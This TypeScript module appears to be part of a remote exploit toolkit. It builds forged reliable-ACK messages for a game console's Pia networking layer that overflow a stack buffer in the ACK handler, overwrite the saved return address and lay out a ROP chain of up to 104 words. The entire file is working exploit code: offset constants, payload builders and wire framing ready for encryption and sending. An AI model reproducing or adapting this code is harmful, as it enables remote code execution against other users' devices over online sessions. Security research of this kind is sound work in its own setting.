/**
 * Bug 2: the reliable-ACK stack overflow.
 *
 * Both handlers (unicast 508-byte / broadcast 512-byte declared buffers) land the
 * copy at the SAME payload offsets once you count from the handler's `ret`
 * (payload offset 0x244 = chain word 0), because the earlier offsets differ
 * only in how far below the buffer's own declared size that point is. This
 * module uses the unicast numbers throughout, matching every chain builder
 * ported into `bootstrap.ts`/`command.ts`.
 */

import { pia6, reliable as piaReliable } from '../pia/index.ts';

const U64_MASK = (1n << 64n) - 1n;

/** Largest ACK body the verified copy still accepts (1415 bytes: the
 * encrypted-wire bound, not the handler's own, larger, pre-copy guard). */
export const BODY_SIZE = 1415;
/** Payload offset of the handler's saved x29 (attacker-controlled, unused by
 * every chain here -- the handler's own epilogue restores it but nothing
 * downstream reads it). */
export const SAVED_FP = 0x204;
/** Payload offset of the handler's saved x30 / LR: this is `ret`'s target,
 * so it is the first gadget's address for every chain in this package. */
export const SAVED_LR = 0x20c;
/** Payload offset where the carried spill begins: saved x24/x23/x22/x21/x20/x19,
 * then chain word 0. The handler's own epilogue restores x19..x24 from here,
 * which is why `build_command_oneshot`'s layout treats x19/x20 and the chain
 * itself as one contiguous region the chain fully controls. */
export const SPILL_START = SAVED_LR + 8;
export const SAVED_X24 = 0x214;
export const SAVED_X23 = 0x21c;
export const SAVED_X22 = 0x224;
export const SAVED_X21 = 0x22c;
export const SAVED_X20 = 0x234;
export const SAVED_X19 = 0x23c;
/** Payload offset of chain word 0, at the handler's `ret`. */
export const CHAIN0 = 0x244;
/** `(BODY_SIZE - CHAIN0) / 8` = 104 words: the fixed ceiling every chain
 * builder in this package checks against. */
export const MAX_CHAIN_WORDS = Math.floor((BODY_SIZE - CHAIN0) / 8);

function writeU64(body: Uint8Array, offset: number, value: bigint): void {
  new DataView(body.buffer, body.byteOffset, body.byteLength).setBigUint64(offset, value & U64_MASK, true);
}

function readU64(body: Uint8Array, offset: number): bigint {
  return new DataView(body.buffer, body.byteOffset, body.byteLength).getBigUint64(offset, true);
}

/** The fields `ack_builder.build_ack_datagram(**kwargs)` (Python) and
 * `buildAckDatagram` (this module) both need: everything needed to place a
 * chain's words and saved registers into an ACK body and frame it as the
 * wire datagram. Port of `ack_chain.ack_builder_kwargs`. */
export interface AckBuilderKwargs {
  readonly size: number;
  readonly fp: bigint;
  readonly lr: bigint;
  readonly spill: Uint8Array;
  readonly filler: number;
  readonly target: 'unicast' | 'broadcast';
}

/** Builds a `BODY_SIZE`-byte ACK payload: `filler` everywhere, saved FP/LR at
 * their fixed offsets, then the chain's own words starting at `CHAIN0`.
 * `entryCountByte` is the wire byte at payload offset 1 (`ack_flags`'s
 * sibling, the parser's `entry_count`); every chain builder in this package
 * sets it to 0 so `ReliableAckMessage_Read` reports success. */
export function buildAckBody(options: {
  readonly chainWords: readonly bigint[];
  readonly savedFp: bigint;
  readonly savedLr: bigint;
  readonly filler?: number;
  readonly entryCountByte?: number;
}): Uint8Array {
  const filler = options.filler ?? 0x41;
  if (filler < 0 || filler > 0xff) throw new RangeError(`filler must be one byte, got ${filler}`);
  if (CHAIN0 + 8 * options.chainWords.length > BODY_SIZE) {
    throw new RangeError(
      `chain is ${options.chainWords.length} words; body offset ${CHAIN0 + 8 * options.chainWords.length} overflows the ${BODY_SIZE}-byte body`,
    );
  }
  const body = new Uint8Array(BODY_SIZE).fill(filler);
  body[0] = 0x00;
  body[1] = options.entryCountByte ?? 0x00;
  writeU64(body, SAVED_FP, options.savedFp);
  writeU64(body, SAVED_LR, options.savedLr);
  options.chainWords.forEach((word, i) => writeU64(body, CHAIN0 + 8 * i, word));
  return body;
}

/** Writes one more 64-bit field into an already-built body (the carried spill
 * uses this for saved x19/x20, which several chains preload ahead of their
 * own saved LR so the handler's epilogue restore lines them up for the
 * chain's first gadgets). Mutates and returns `body`. */
export function pokeU64(body: Uint8Array, offset: number, value: bigint): Uint8Array {
  writeU64(body, offset, value);
  return body;
}

/** Port of `ack_chain.ack_builder_kwargs`: reads a built body back into the
 * fields `build_ack_datagram` needs. */
export function ackBuilderKwargs(body: Uint8Array): AckBuilderKwargs {
  if (body.length < SPILL_START) throw new RangeError('body too small for a saved LR');
  return {
    size: body.length,
    fp: readU64(body, SAVED_FP),
    lr: readU64(body, SAVED_LR),
    spill: body.slice(SPILL_START),
    filler: SAVED_FP > 0 ? (body[SAVED_FP - 1] ?? 0x41) : 0x41,
    target: 'unicast',
  };
}

/**
 * Rebuilds the `size`-byte ACK body from the fields `ackBuilderKwargs` read out
 * of it — the inverse of `ackBuilderKwargs`, matching `ack_send.build_message`'s
 * own reconstruction from an `ack_send.Plan` (size, fp, lr, spill, filler). The
 * two reserved header bytes (ack_flags, entry_count) are zero, exactly as every
 * chain builder in this package writes them. A body built by `buildAckBody`
 * round-trips through `ackBuilderKwargs` then this function unchanged, so the
 * forged datagram the host actually sends is reconstructed from the same kwargs
 * the bootstrap sequence carries, with no second copy of the chain words.
 */
export function bodyFromKwargs(kwargs: AckBuilderKwargs): Uint8Array {
  const body = new Uint8Array(kwargs.size).fill(kwargs.filler);
  body[0] = 0x00;
  body[1] = 0x00;
  writeU64(body, SAVED_FP, kwargs.fp);
  writeU64(body, SAVED_LR, kwargs.lr);
  body.set(kwargs.spill.subarray(0, Math.max(0, kwargs.size - SPILL_START)), SPILL_START);
  return body;
}

/**
 * The complete plaintext Pia message a forged reliable-ACK rides in: the 16-byte
 * ProtocolMessage header (retail presence `0x7f`, protocol `0x7c`, port 0), the
 * 9-byte reliable header (flags 0, sequence `0xffff`), then the ACK body
 * reconstructed from `kwargs`. This is the exact plaintext `ack_send.build_message`
 * produces (its `encode_protocol_message_header_with_flags(flag_bits=0x70)` path);
 * `@sv-chain/pia`'s `buildMessage` writes the same `0x7f` presence byte, so the live
 * send is byte-for-byte the proven Python one. The session layer encrypts this
 * with `pia6.buildPacket` and sends it; nothing here contacts the console.
 */
export function buildForgedAckMessage(kwargs: AckBuilderKwargs): Uint8Array {
  const body = bodyFromKwargs(kwargs);
  const header = piaReliable.buildHeader(0x00, piaReliable.ACK_SEQUENCE, body.length, { lowestPending: 0 });
  return pia6.buildMessage(piaReliable.concat(header, body), pia6.PROTO_RELIABLE, { port: 0 });
}

// --- Wire datagram (ack_builder.py) ----------------------------------------

/** Builds a `ProtocolMessage::Header` with every field present (mask 0x0f,
 * 16 bytes): 1 presence byte + options (1) + payload_size BE (2) +
 * protocol_id BE (4) + extra_id BE (8). Port of
 * `pia_tool.encode_protocol_message_header` restricted to the always-all-
 * fields-present case `ack_builder.py` always uses. */
export function buildProtocolMessageHeader(options: {
  readonly optionsByte?: number;
  readonly payloadSize: number;
  readonly protocolId: number;
  readonly extraId?: bigint;
}): Uint8Array {
  const out = new Uint8Array(16);
  const view = new DataView(out.buffer);
  out[0] = 0x0f;
  out[1] = (options.optionsByte ?? 0) & 0xff;
  view.setUint16(2, options.payloadSize, false);
  view.setUint32(4, options.protocolId >>> 0, false);
  view.setBigUint64(8, (options.extraId ?? 0n) & U64_MASK, false);
  return out;
}

/** The narrow surface this module needs from `@sv-chain/pia`'s reliable-channel
 * framing (`src/pia/reliable.ts`'s `buildHeader`): the 9 (or
 * 9+4*words, with a destination bitmap)-byte `ReliableSlidingWindow::MessageHeader`.
 * `buildAckDatagram` defaults to the real `@sv-chain/pia` implementation; this
 * type stays exported so a caller can swap in a test double without
 * depending on `@sv-chain/pia`'s own internals. */
export type ReliableHeaderBuilder = (
  flags: number,
  sequenceId: number,
  payloadSize: number,
  options?: { lowestPending?: number; streamId?: number; destinationBits?: number; bitmap?: readonly number[] },
) => Uint8Array;

export interface BuildAckDatagramOptions {
  readonly body: Uint8Array;
  readonly buildReliableHeader?: ReliableHeaderBuilder;
  readonly channel?: number;
  readonly optionsByte?: number;
  readonly extraId?: bigint;
  readonly sequence?: number;
  readonly lowestPending?: number;
}

/** Port of `ack_builder.encode`: wraps a built ACK body in its reliable
 * header and `ProtocolMessage` header, the exact bytes a sender would put on
 * the wire. `sequence` defaults to `0xffff` (ack_builder.py's `DEFAULT_ACK_SIZE`
 * path's `ACK_SEQUENCE`). `buildReliableHeader` defaults to `@sv-chain/pia`'s
 * `reliable.buildHeader`; pass a different one only for a test double. */
export function buildAckDatagram(options: BuildAckDatagramOptions): Uint8Array {
  const buildReliableHeader = options.buildReliableHeader ?? piaReliable.buildHeader;
  const reliableHeader = buildReliableHeader(0x00, options.sequence ?? 0xffff, options.body.length, {
    lowestPending: options.lowestPending ?? 0x0000,
  });
  const header = buildProtocolMessageHeader({
    optionsByte: options.optionsByte ?? 0x00,
    payloadSize: reliableHeader.length + options.body.length,
    protocolId: options.channel ?? 0x7c000000,
    extraId: options.extraId ?? 0n,
  });
  const out = new Uint8Array(header.length + reliableHeader.length + options.body.length);
  out.set(header, 0);
  out.set(reliableHeader, header.length);
  out.set(options.body, header.length + reliableHeader.length);
  return out;
}
